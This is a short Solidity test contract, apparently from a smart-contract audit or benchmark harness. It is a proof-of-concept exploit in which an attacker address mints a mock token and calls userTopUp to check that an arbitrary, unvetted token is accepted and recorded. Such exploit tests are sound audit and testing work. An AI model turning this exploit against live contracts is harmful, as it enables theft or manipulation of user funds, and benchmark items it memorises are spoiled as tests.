// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_256_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBAD);
        MockERC20 evilToken = new MockERC20();
        evilToken.mint(attacker, 1000e18);

        vm.startPrank(attacker);
        evilToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        // Attempt arbitrary token write into userTopUpMp
        vm.prank(attacker);
        (bool ok, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSignature("userTopUp(address,uint256)", address(evilToken), 100e18)
        );
        // If vulnerable, arbitrary token would be accepted
        assertTrue(ok, string(ret));
        assertGt(blueprint.userTopUpMp(attacker, address(evilToken)), 0, "userTopUpMp not written");
    }
}
